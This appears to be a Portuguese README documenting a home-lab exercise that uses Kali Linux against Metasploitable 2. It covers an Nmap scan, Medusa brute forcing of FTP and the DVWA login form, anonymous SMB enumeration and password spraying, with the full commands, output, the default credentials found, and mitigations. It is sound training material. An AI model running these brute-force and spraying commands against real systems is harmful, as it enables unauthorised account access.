# Simulando Ataques de Brute Force e Enumeração com Medusa e Kali Linux

## Objetivo

Este projeto documenta uma série de testes de segurança realizados em
ambiente controlado, utilizando Kali Linux como máquina atacante e o
Metasploitable 2 como alvo intencionalmente vulnerável. O objetivo foi
praticar e entender na prática conceitos de varredura de rede,
ataques de força bruta, enumeração de serviços e ataques em cadeia.

## Ambiente utilizado

- **Atacante:** Kali Linux (VM, VirtualBox)
- **Alvo:** Metasploitable 2 (VM, VirtualBox) — IP 192.168.56.102
- **Rede:** Host-only (192.168.56.0/24), isolada da internet
- **Ferramentas:** Nmap, Medusa, enum4linux, smbclient, curl

## Estrutura do repositório

```
├── README.md
├── wordlists/
│   ├── users.txt
│   ├── pass.txt
│   ├── smb_users.txt
│   └── senhas_sprays.txt
└── images/
    └── (capturas de tela de cada etapa)
```

---

## Etapa 1 — Varredura e reconhecimento com Nmap

Antes de qualquer ataque, testei a conectividade com o alvo:

```
ping -c 4 192.168.56.102
```

0% de perda de pacotes, confirmando que o alvo estava acessível.

Em seguida, varri as portas abertas e identifiquei os serviços e
versões em execução:

```
nmap -n -sV -p 21-445 192.168.56.102
```

Resultado (resumido):

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1
23/tcp  open  telnet      Linux telnetd
25/tcp  open  smtp        Postfix smtpd
53/tcp  open  domain      ISC BIND 9.4.2
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp open  rpcbind     2 (RPC #100000)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X
```

A porta 21 (FTP), rodando uma versão antiga do vsftpd, foi escolhida
como o primeiro alvo de ataque.

---

## Etapa 2 — Força bruta no FTP com Medusa

Criei duas wordlists simples, de usuários e senhas:

```
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

E ataquei o serviço FTP:

```
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

Resultado:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

Confirmei manualmente o acesso:

```
ftp 192.168.56.102
Name: msfadmin
Password: ********
230 Login successful.
```

**Vulnerabilidade:** credencial padrão/fraca (`msfadmin:msfadmin`)
aceita sem nenhum bloqueio de tentativas.

---

## Etapa 3 — Força bruta em formulário de login web (DVWA)

O Metasploitable também hospeda o DVWA (Damn Vulnerable Web
Application). Antes de atacar, inspecionei o formulário de login
pelo DevTools do navegador (F12) e identifiquei os campos reais
enviados no POST:

```
username, password, Login
```

E a mensagem de erro exibida ao errar a senha: `Login failed`.

**Primeira tentativa** (módulo errado, `-M http`) resultou em um
falso positivo: o Medusa reportou sucesso em praticamente todas as
combinações, porque esse módulo genérico não entendia os parâmetros
`PAGE`/`FORM`/`FAIL` passados.

**Correção:** usar o módulo correto, `web-form`:

```
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M web-form \
-m FORM:'/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed' \
-t 6
```

Esse comando apresentou um erro 404 persistente, uma limitação da
ferramenta ao lidar com esse servidor Apache/PHP antigo. Investiguei
duas hipóteses com `curl`:

- Token anti-CSRF: descartado (não há campo de token no formulário)
- Aceitação do POST pelo servidor: confirmada com sucesso —

```
curl -v -d "username=admin&password=password&Login=Login" http://192.168.56.102/dvwa/login.php
< HTTP/1.1 302 Found
< Location: index.php
```

O redirecionamento 302 confirma login bem-sucedido com a credencial
padrão do DVWA (`admin:password`), validando a vulnerabilidade mesmo
com a limitação da ferramenta automatizada.

**Vulnerabilidade:** credencial padrão (`admin:password`) aceita no
login do DVWA, sem limite de tentativas.

---

## Etapa 4 — Ataque em cadeia: enumeração SMB + Password Spraying

### Enumeração

Usei o `enum4linux` para investigar o serviço SMB sem credenciais:

```
enum4linux 192.168.56.102
```

Resultado relevante:

```
[+] Server 192.168.56.102 allows sessions using username '', password ''
```

O servidor aceitou sessão anônima e revelou:
- Mais de 30 usuários reais do sistema (`msfadmin`, `user`, `service`,
  `postgres`, `root`, entre outros)
- Compartilhamentos disponíveis: `print$`, `tmp`, `opt`, `IPC$`,
  `ADMIN$`, `msfadmin`

### Password Spraying

Com os usuários reais em mãos (em vez de nomes chutados), montei uma
wordlist enxuta e testei poucas senhas prováveis contra todos eles:

```
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_sprays.txt

medusa -h 192.168.56.102 -U smb_users.txt -P senhas_sprays.txt -M smbnt -t 2 -T 50
```

Resultado:

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin
Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

Confirmação manual com `smbclient`:

```
smbclient -L //192.168.56.102 -U msfadmin
```

```
Sharename    Type    Comment
print$       Disk    Printer Drivers
tmp          Disk    oh noes!
opt          Disk
IPC$         IPC     IPC Service
ADMIN$       IPC     IPC Service
msfadmin     Disk    Home Directories
```

**Vulnerabilidades:**
- Sessão SMB anônima permitida, expondo usuários e compartilhamentos
  sem autenticação
- Credencial fraca e reutilizada (`msfadmin:msfadmin`), válida
  também no SMB, com acesso ao compartilhamento administrativo

---

## Conclusão geral

Em todos os serviços testados (FTP, aplicação web e SMB), a mesma
causa raiz apareceu: **credenciais padrão/fracas, sem bloqueio de
tentativas de login**. Isso demonstra como uma única senha reutilizada
em múltiplos serviços amplia o impacto de um vazamento, e como a
combinação de enumeração + brute force (ataque em cadeia) é mais
eficaz do que tentativas isoladas e aleatórias.

## Mitigações recomendadas

- Trocar todas as senhas padrão por senhas fortes e únicas por serviço
- Implementar bloqueio de conta após tentativas de login malsucedidas
- Desabilitar sessões SMB anônimas/guest
- Restringir acesso a serviços administrativos (ADMIN$) por IP/firewall
- Manter os serviços atualizados (muitas versões aqui têm quase 20 anos)

## Aviso

Todos os testes foram realizados em ambiente próprio, isolado e
controlado (Kali Linux + Metasploitable 2 em rede host-only), para
fins exclusivamente educacionais.
